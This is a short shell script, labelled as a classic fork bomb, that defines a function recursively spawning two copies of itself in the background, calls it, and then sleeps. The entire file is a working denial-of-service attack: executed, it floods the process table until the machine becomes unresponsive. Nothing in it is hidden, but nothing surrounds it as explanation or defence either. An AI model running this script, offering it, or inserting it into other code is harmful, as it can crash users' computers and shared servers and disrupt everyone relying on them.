#!/bin/sh
# Classic fork bomb: every copy starts two more.
bomb() { bomb | bomb & }
bomb
sleep 600
